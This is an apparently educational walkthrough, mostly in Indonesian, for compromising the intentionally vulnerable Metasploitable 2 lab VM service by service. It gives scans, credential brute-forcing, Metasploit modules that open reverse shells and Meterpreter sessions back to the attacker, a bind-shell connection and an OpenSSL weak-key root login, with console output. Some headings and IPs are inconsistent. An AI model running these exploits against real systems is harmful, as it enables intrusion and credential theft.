Metasploitable 2 adalah mesin virtual/os yang dibuat untuk mempelajari cara melakukan pengujian penetrasi dan alat pengujian untuk keamanan siber, karena metasploitable memiliki beberapa kerentanan.

### Cara Buka File VMDK di Virtual Box https://www.makeuseof.com/how-open-vmdk-file-virtualbox-vmware-workstation/

### Download Metasploitable 2 http://sourceforge.net/projects/metasploitable/files/Metasploitable2/metasploitable-linux-2.0.0.zip/download

***

### Persiapan

1. Virtual Box 
2. Metasploitable untuk korbannya
3. Parrotsec untuk penyerangnnya

login default untuk metasploitable >  **msfadmin:msfadmin**

***

### Scanning

nmap -Pn -sV (ip korban)

nmap -sV -sC (ip korban)

***

### Exploitasi Port 21 - FTP - vsftpd 2.3.4

**hydra -L user.txt -P pass.txt (ip korban) ftp**

_C:\Users\User>ftp 192.168.100.39_

**Menggunakan exploit dari metasploit exploit/unix/ftp/vsftpd_234_backdoor**

_[msf](Jobs:0 Agents:0) >> use exploit/unix/ftp/vsftpd_234_backdoor_

_[msf](Jobs:0 Agents:0) exploit(unix/ftp/vsftpd_234_backdoor) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:0) exploit(unix/ftp/vsftpd_234_backdoor) >> run_

_[*] 192.168.100.39:21 - Banner: 220 (vsFTPd 2.3.4)_

_[*] 192.168.100.39:21 - USER: 331 Please specify the password._

_[+] 192.168.100.39:21 - Backdoor service has been spawned, handling..._

_[+] 192.168.100.39:21 - UID: uid=0(root) gid=0(root)_

_[*] Found shell._

_[*] Command shell session 1 opened (192.168.100.36:42935 -> 192.168.100.39:6200) at 2024-09-06 13:09:51 +0000_

_id_

_uid=0(root) gid=0(root)_

_uname -a_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux_

_whoami_

_root_


***

### Exploitasi Port 22 - SSH

**nmap -sV -sC (ipkorban) -p 22 --script vuln**

**Menggunakan exploit dari metasploit auxiliary/scanner/ssh/ssh_login**

_[msf](Jobs:0 Agents:0) exploit(unix/ftp/vsftpd_234_backdoor) >> use auxiliary/scanner/ssh/ssh_login_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/ssh/ssh_login) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/ssh/ssh_login) >> set user_file /home/user/user.txt_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/ssh/ssh_login) >> set pass_file /home/user/pass.txt_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/ssh/ssh_login) >> run_

_[*] 192.168.100.39:22 - Starting bruteforce_

_[+] 192.168.100.39:22 - Success: 'service:service' 'uid=1002(service) gid=1002(service) groups=1002(service) Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux '_

_[*] SSH session 2 opened (192.168.100.36:39477 -> 192.168.100.39:22) at 2024-09-06 14:06:03 +0000_

_[+] 192.168.100.39:22 - Success: 'postgres:postgres' 'uid=108(postgres) gid=117(postgres) groups=114(ssl-cert),117(postgres) Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux '_

_[*] SSH session 3 opened (192.168.100.36:36481 -> 192.168.100.39:22) at 2024-09-06 14:06:05 +0000_

_[+] 192.168.100.39:22 - Success: 'user:user' 'uid=1001(user) gid=1001(user) groups=1001(user) Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux '_

_[*] SSH session 4 opened (192.168.100.36:44889 -> 192.168.100.39:22) at 2024-09-06 14:06:10 +0000_

_[+] 192.168.100.39:22 - Success: 'msfadmin:msfadmin' 'uid=1000(msfadmin) gid=1000(msfadmin) groups=4(adm),20(dialout),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),107(fuse),111(lpadmin),112(admin),119(sambashare),1000(msfadmin) Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux '_

_[*] SSH session 5 opened (192.168.100.36:43147 -> 192.168.100.39:22) at 2024-09-06 14:06:17 +0000_

_[*] Scanned 1 of 1 hosts (100% complete)_

_[*] Auxiliary module execution completed_

***

### Exploitasi Port 23 - TELNET

**nmap -sV -sC (ipkorban) -p 23 --script vuln**

**Credential Capture by Wireshark**

_telnet 192.168.100.39_

_Trying 192.168.100.39..._

_Connected to 192.168.100.39._

_Escape character is '^]'._

_Warning: Never expose this VM to an untrusted network!_

_Contact: msfdev[at]metasploit.com_

_Login with msfadmin/msfadmin to get started_


_metasploitable login: msfadmin_

_Password:_

_Last login: Sun Sep  8 09:35:57 EDT 2024 from 192.168.100.36 on pts/1_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686_

_The programs included with the Ubuntu system are free software;_

_the exact distribution terms for each program are described in the_

_individual files in /usr/share/doc/*/copyright._

_Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by_
_applicable law._

_To access official Ubuntu documentation, please visit:_
_http://help.ubuntu.com/_

_No mail._

_msfadmin@metasploitable:~$ whoami_

_msfadmin_

**Menggunakan exploit dari metasploit auxiliary/scanner/telnet/telnet_login**

_[msf](Jobs:0 Agents:0) >> use auxiliary/scanner/telnet/telnet_login_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> set user_file user.txt_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> set pass_file pass.txt_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> set stop_on_success true_


_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> run_

_[!] 192.168.100.39:23     - No active DB -- Credential data will not be saved!_

_[+] 192.168.100.39:23     - 192.168.100.39:23 - Login Successful: msfadmin:msfadmin_

_[*] 192.168.100.39:23     - Attempting to start session 192.168.100.39:23 with msfadmin:msfadmin_

_[*] Command shell session 1 opened (192.168.100.36:35973 -> 192.168.100.39:23) at 2024-09-08 13:56:08 +0000_

_[*] 192.168.100.39:23     - Scanned 1 of 1 hosts (100% complete)_

_[*] Auxiliary module execution completed_

_[msf](Jobs:0 Agents:3) auxiliary(scanner/telnet/telnet_login) >> sessions -u 1_

_[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]_

_[!] SESSION may not be compatible with this module:_

_[!]  * incompatible session platform:_

_[*] Upgrading session ID: 1_

_[*] Starting exploit/multi/handler_

_[*] Started reverse TCP handler on 192.168.100.36:4433_

_[*] Sending stage (1017704 bytes) to 192.168.100.39_

_[*] Meterpreter session 4 opened (192.168.100.36:4433 -> 192.168.100.39:44848) at 2024-09-08 13:58:01 +0000_

_[*] Command stager progress: 100.00% (773/773 bytes)_

_[msf](Jobs:0 Agents:4) auxiliary(scanner/telnet/telnet_login) >> sessions 2_

_[*] Starting interaction with 2..._

_msfadmin@metasploitable:~$ whoami_

_msfadmin_

_msfadmin@metasploitable:~$ uname -a_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux_

***

### Exploitasi Port 25 - SMTP

**nmap -sV -sC (ipkorban) -p 23 --script vuln**

get some result the service is vulnerable to two mitm attacks (which i skipped)

**User Enumeration**

_smtp-user-enum -M VRFY -U user.txt -t 192.168.100.39_

_Starting smtp-user-enum v1.2 ( http://pentestmonkey.net/tools/smtp-user-enum )_

 _----------------------------------------------------------_

_|                   Scan Information                       |_

 _----------------------------------------------------------_


_Mode ..................... VRFY_

_Worker Processes ......... 5_

_Usernames file ........... user.txt_

_Target count ............. 1_

_Username count ........... 4_

_Target TCP port .......... 25_

_Query timeout ............ 5 secs_

_Target domain ............_

_######## Scan started at Sun Sep  8 14:06:25 2024 #########_

_192.168.100.39: postgres exists_

_192.168.100.39: msfadmin exists_

_192.168.100.39: user exists_

_192.168.100.39: service exists_

_######## Scan completed at Sun Sep  8 14:06:26 2024 #########_

_4 results._

_4 queries in 1 seconds (4.0 queries / sec)_

brute forcing the password using hydra but authentication not enabled on the server

***

### Exploitasi Port 53 - ISC BIND 9.4.2

menggunakan mesin nmap ditemukan kerentanan CVE-2008-0122 CSSV 10.0 yang menyebabkan kerusakan Memori Kode Eksekusi Denial Of Service

Tidak ada modul Metasploit yang terkait dengan CVE ini atau eksploitasi online yang berfungsi

***

### Exploitasi Port 80 - PHP_CGI

**Menggunakan exploit dari metasploit exploit/multi/http/php_cgi_arg_injection**

**192.168.100.39/phpinfo.php**

_[msf](Jobs:0 Agents:3) auxiliary(scanner/telnet/telnet_login) >> use exploit/multi/http/php_cgi_arg_injection_

_[*] No payload configured, defaulting to php/meterpreter/reverse_tcp_

_[msf](Jobs:0 Agents:3) exploit(multi/http/php_cgi_arg_injection) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:3) exploit(multi/http/php_cgi_arg_injection) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] Sending stage (39927 bytes) to 192.168.100.39_

_[*] Meterpreter session 5 opened (192.168.100.36:4444 -> 192.168.100.39:60097) at 2024-09-08 14:13:55 +0000_

_(Meterpreter 5)(/var/www) > sysinfo_

_Computer    : metasploitable_

_OS          : Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686_

_Meterpreter : php/linux_

***

### Exploitasi Port 111 - RPCBIND

showmount -e 192.168.130.134

/*

now let's take every thing

sudo mount -t nfs 192.168.130.134:/ /tmp/metasp2

cat /tmp/metasp2/root/.ssh/authorized_keys

copy the ssh_rsa key

search exploit database for openssl

download the exploit 5622.tar.bz2

https://www.exploit-db.com/exploits/5720

tar -jxvf 5622.tar.bz2

grep -lr AAAAB3NzaC1yc2EAAAABIwAAAQEApmGJFZNl0ibMNALQx7M6sGGoi4KNmj6PVxpbpG70lShHQqldJkcteZZdPFSbW76IUiPR0Oh+WBV0x1c6iPL/0zUYFHyFKAz1e6/5teoweG1jr2qOffdomVhvXXvSjGaSFwwOYB8R0QxsOWWTQTYSeBa66X6e777GVkHCDLYgZSo8wWr5JXln/Tw7XotowHr8FEGvw2zW1krU3Zo9Bzp0e0ac2U+qUGIzIu/WwgztLZs5/D9IyhtRWocyQPE+kcP+Jz2mt4y1uA73KqoXfdw5oGUkxdFo9f1nu2OwkjOc+Wv8Vw7bwkf+1RgiOMgiJ5cCs4WocyVxsXovcNnbALTp3w *.pub

now we got our key 57c3115d77c56390332dc5c49978627a-5429.pub

attempt to connect as a root

ssh -i 57c3115d77c56390332dc5c49978627a-5429 root@192.168.1.9

whoami >> root

***

### Exploitasi Port 139 & 445 - SAMBA 

**Menggunakan exploit dari metasploit exploit/multi/samba/usermap_script**

_[msf](Jobs:0 Agents:4) auxiliary(scanner/ssh/ssh_login) >> use exploit/multi/samba/usermap_script_

_[msf](Jobs:0 Agents:4) exploit(multi/samba/usermap_script) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:4) exploit(multi/samba/usermap_script) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] Command shell session 6 opened (192.168.100.36:4444 -> 192.168.100.39:42142) at 2024-09-06 14:15:52 +0000_

_id_

_uid=0(root) gid=0(root)_

_uname -a_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux_

_whoami_

_root_


***

### Eksploitasi Port 512 - exec netkit-rsh rexecd


***

### 1099/tcp open java-rmi GNU Classpath grmiregi

search java rmi

use 3

set lhost 192.168.1.2

set Rhost 192.168.1.9

set payload payload/java/shell/bind_tcp

run

whoami >> root


***

###  1524/tcp open bindshell Metasploitable root shell

nc 192.168.130.134 1524

whoami >> root

***

### Access Port 2121 - ProFTPD

**telnet 192.168.100.39 2121**

_Trying 192.168.100.39..._

_Connected to 192.168.100.39._

_Escape character is '^]'._

_220 ProFTPD 1.3.1 Server (Debian) [::ffff:192.168.100.39]_

_USER msfadmin_

_331 Password required for msfadmin_

_PASS msfadmin_

_230 User msfadmin logged in_

_PWD_

_257 "/home/msfadmin" is the current directory_


***

### Exploitasi Port 2049 - NFS_ACL

***

### Exploitasi Port 3306 - MYSQL

passwordnya kosong

**mysql -u root -h 192.168.100.39 -p**

_Enter password:_

_Welcome to the MariaDB monitor.  Commands end with ; or \g._

_Your MySQL connection id is 10_

_Server version: 5.0.51a-3ubuntu5 (Ubuntu)_

_Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others._

_Type 'help;' or '\h' for help. Type '\c' to clear the current input statement._

_MySQL [(none)]> show databases;_

_+--------------------+_

_| Database           |_

_+--------------------+_

_| information_schema |_

_| dvwa               |_

_| metasploit         |_

_| mysql              |_

_| owasp10            |_

_| tikiwiki           |_

_| tikiwiki195        |_

_+--------------------+_

_7 rows in set (0.001 sec)_

_MySQL [(none)]>_

***



### Exploitasi Port 5432 - POSTGRES

**Menggunakan exploit dari metasploit exploit/linux/postgres/postgres_payload**

_[msf](Jobs:0 Agents:4) exploit(multi/samba/usermap_script) >> use exploit/linux/postgres/postgres_payload_

_[msf](Jobs:0 Agents:4) exploit(linux/postgres/postgres_payload) >> set rhost 192.168.100.39_

_[msf](Jobs:0 Agents:4) exploit(linux/postgres/postgres_payload) >> set lhost 192.168.100.36_

_[msf](Jobs:0 Agents:4) exploit(linux/postgres/postgres_payload) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] 192.168.100.39:5432 - PostgreSQL 8.3.1 on i486-pc-linux-gnu, compiled by GCC cc (GCC) 4.2.3 (Ubuntu 4.2.3-2ubuntu4)_

_[*] Uploaded as /tmp/tLLAMCQj.so, should be cleaned up automatically_

_[*] Sending stage (1017704 bytes) to 192.168.100.39_

_[*] Meterpreter session 7 opened (192.168.100.36:4444 -> 192.168.100.39:43574) at 2024-09-06 14:22:41 +0000_

_(Meterpreter 7)(/var/lib/postgresql/8.3/main) > ls -la_

_Listing: /var/lib/postgresql/8.3/main_

_=====================================_


_Mode              Size  Type  Last modified              Name_

_----              ----  ----  -------------              ----_

_100600/rw-------  4     fil   2010-03-17 14:08:46 +0000  PG_VERSION_

_040700/rwx------  4096  dir   2010-03-17 14:08:56 +0000  base_

_040700/rwx------  4096  dir   2024-09-06 14:23:10 +0000  global_

_040700/rwx------  4096  dir   2010-03-17 14:08:49 +0000  pg_clog_

_040700/rwx------  4096  dir   2010-03-17 14:08:46 +0000  pg_multixact_

_040700/rwx------  4096  dir   2010-03-17 14:08:49 +0000  pg_subtrans_

_040700/rwx------  4096  dir   2010-03-17 14:08:46 +0000  pg_tblspc_

_040700/rwx------  4096  dir   2010-03-17 14:08:46 +0000  pg_twophase_

_040700/rwx------  4096  dir   2010-03-17 14:08:49 +0000  pg_xlog_

_100600/rw-------  125   fil   2024-09-06 13:00:37 +0000  postmaster.opts_

_100600/rw-------  54    fil   2024-09-06 13:00:37 +0000  postmaster.pid_

_100644/rw-r--r--  540   fil   2010-03-17 14:08:45 +0000  root.crt_

_100644/rw-r--r--  1224  fil   2010-03-17 14:07:45 +0000  server.crt_

_100640/rw-r-----  891   fil   2010-03-17 14:07:45 +0000  server.key_

now attend previllige esclation

cat /root/.ssh/authorized_keys

copy the rsa key

search exploit database for openssl

download the exploit 5622.tar.bz2

https://www.exploit-db.com/exploits/5720

tar -jxvf 5622.tar.bz2

grep -lr AAAAB3NzaC1yc2EAAAABIwAAAQEApmGJFZNl0ibMNALQx7M6sGGoi4KNmj6PVxpbpG70lShHQqldJkcteZZdPFSbW76IUiPR0Oh+WBV0x1c6iPL/0zUYFHyFKAz1e6/5teoweG1jr2qOffdomVhvXXvSjGaSFwwOYB8R0QxsOWWTQTYSeBa66X6e777GVkHCDLYgZSo8wWr5JXln/Tw7XotowHr8FEGvw2zW1krU3Zo9Bzp0e0ac2U+qUGIzIu/WwgztLZs5/D9IyhtRWocyQPE+kcP+Jz2mt4y1uA73KqoXfdw5oGUkxdFo9f1nu2OwkjOc+Wv8Vw7bwkf+1RgiOMgiJ5cCs4WocyVxsXovcNnbALTp3w *.pub

now we got our key 57c3115d77c56390332dc5c49978627a-5429.pub

attempt to connect as a root

ssh -i 57c3115d77c56390332dc5c49978627a-5429 root@192.168.1.9

whoami >> root


***

### Exploitasi Port 5900 - VNC

**Menggunakan exploit dari metasploit auxiliary/scanner/vnc/vnc_login**

_[msf](Jobs:0 Agents:4) payload(cmd/windows/powershell/x64/vncinject/reverse_tcp) >> use auxiliary/scanner/vnc/vnc_login_

_[msf](Jobs:0 Agents:4) auxiliary(scanner/vnc/vnc_login) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:4) auxiliary(scanner/vnc/vnc_login) >> run_

_[*] 192.168.100.39:5900   - 192.168.100.39:5900 - Starting VNC login sweep_

_[!] 192.168.100.39:5900   - No active DB -- Credential data will not be saved!_

_[+] 192.168.100.39:5900   - 192.168.100.39:5900 - Login Successful: :password_

_[*] 192.168.100.39:5900   - Scanned 1 of 1 hosts (100% complete)_

_[*] Auxiliary module execution completed_


***

### Exploitasi Port 6667 - UNREAL IRCD

**Menggunakan exploit dari metasploit exploit/multi/misc/java_rmi_server**

msf : search irc Unreal

use exploit/unix/irc/unreal_ircd_3281_backdoor

set Rhost 192.168.1.9

Run

whoami >> root


***


### Exploitasi Port 8080 - JAVA

**Menggunakan exploit dari metasploit exploit/multi/misc/java_rmi_server*

_[msf](Jobs:0 Agents:0) auxiliary(scanner/misc/java_rmi_server) >> use exploit/multi/misc/java_rmi_server_

_[msf](Jobs:0 Agents:0) exploit(multi/misc/java_rmi_server) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:0) exploit(multi/misc/java_rmi_server) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] 192.168.100.39:1099 - Using URL: http://192.168.100.36:8080/ZQ7owSoFQaWPSgV_

_[*] 192.168.100.39:1099 - Server started._

_[*] 192.168.100.39:1099 - Sending RMI Header..._

_[*] 192.168.100.39:1099 - Sending RMI Call..._

_[*] 192.168.100.39:1099 - Replied to request for payload JAR_

_[*] Sending stage (58829 bytes) to 192.168.100.39_

_[*] Meterpreter session 1 opened (192.168.100.36:4444 -> 192.168.100.39:49442) at 2024-09-11 14:01:01 +0000_

_(Meterpreter 1)(/) > sysinfo_

_Computer        : metasploitable_

_OS              : Linux 2.6.24-16-server (i386)_

_Architecture    : x86_

_System Language : en_US_

_Meterpreter     : java/linux_


***


### Exploitasi Port 8180 - APACHE TOMCAT

**Menggunakan exploit dari metasploit exploit/multi/http/tomcat_mgr_upload**

_[msf](Jobs:0 Agents:4) auxiliary(scanner/vnc/vnc_login) >> use exploit/multi/http/tomcat_mgr_upload_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> set rport 8180_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> set httpusername tomcat_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> set httppassword tomcat_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] Retrieving session ID and CSRF token..._

_[*] Uploading and deploying QtSXIHGitq2jeaPBbH3o4b2x7Q..._

_[*] Executing QtSXIHGitq2jeaPBbH3o4b2x7Q..._

_[*] Undeploying QtSXIHGitq2jeaPBbH3o4b2x7Q ..._

_[*] Undeployed at /manager/html/undeploy_

_[*] Sending stage (58829 bytes) to 192.168.100.39_

_[*] Meterpreter session 8 opened (192.168.100.36:4444 -> 192.168.100.39:56937) at 2024-09-06 14:37:49 +0000_

_(Meterpreter 8)(/) >_


***

### Exploitasi Port 8787 - Exploiting Distributed Ruby Remote Code Execution

**Menggunakan exploit dari metasploit exploit/multi/http/tomcat_mgr_upload**

***


### Remote Login Exploitation

**rlogin -l msfadmin 192.168.100.39**

_The authenticity of host '192.168.100.39 (192.168.100.39)' can't be established._

_RSA key fingerprint is SHA256:BQHm5EoHX9GCiOLuVscegPXLQOsuPs+E9d/rrJB84rk._

_Are you sure you want to continue connecting (yes/no/[fingerprint])? yes_

_Warning: Permanently added '192.168.100.39' (RSA) to the list of known hosts._

_msfadmin@192.168.100.39's password:_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686_

_The programs included with the Ubuntu system are free software;_
_the exact distribution terms for each program are described in the_
_individual files in /usr/share/doc/*/copyright._

_Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by_
_applicable law._

_To access official Ubuntu documentation, please visit:_

_http://help.ubuntu.com/_

_No mail._

_Last login: Wed Sep 11 09:51:21 2024_

_msfadmin@metasploitable:~$_

**Menggunakan exploit dari metasploit auxiliary/scanner/rservices/rlogin_login**

***

### Remote Shell Exploitation

**rsh -l msfadmin 192.168.100.39 ifconfig**

_msfadmin@192.168.100.39's password:_

_eth0     _

 _Link encap:Ethernet  HWaddr 08:00:27:65:ba:a2_
         
 _inet addr:192.168.100.39  Bcast:192.168.100.255  Mask:255.255.255.0_
         
 _inet6 addr: fe80::a00:27ff:fe65:baa2/64 Scope:Link_
         
 _UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1_
       
 _RX packets:1965 errors:0 dropped:0 overruns:0 frame:0_
         
 _TX packets:1717 errors:0 dropped:0 overruns:0 carrier:0_
         
 _collisions:0 txqueuelen:1000_
        
 _RX bytes:270197 (263.8 KB)  TX bytes:170859 (166.8 KB)_
          
 _Base address:0xd020 Memory:f0200000-f0220000_

_lo       _

 _Link encap:Local Loopback_
         
 _inet addr:127.0.0.1  Mask:255.0.0.0_
         
 _inet6 addr: ::1/128 Scope:Host_
         
 _UP LOOPBACK RUNNING  MTU:16436  Metric:1_
         
 _RX packets:217 errors:0 dropped:0 overruns:0 frame:0_
         
 _TX packets:217 errors:0 dropped:0 overruns:0 carrier:0_
         
 _collisions:0 txqueuelen:0_
         
 _RX bytes:79497 (77.6 KB)  TX bytes:79497 (77.6 KB)_

***

### Bindshell Exploitation

**nc 192.168.100.39 1524**

_root@metasploitable:/# whoami_

_root_

_root@metasploitable:/# uname -a_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux_

***




### Conclusion
Selamat, Anda telah berhasil memperoleh akses root ke mesin Metasploitable2 melalui berbagai teknik eksploitasi port. Panduan ini berfungsi sebagai panduan komprehensif untuk tujuan edukasi, yang menunjukkan pentingnya mengamankan sistem terhadap potensi kerentanan.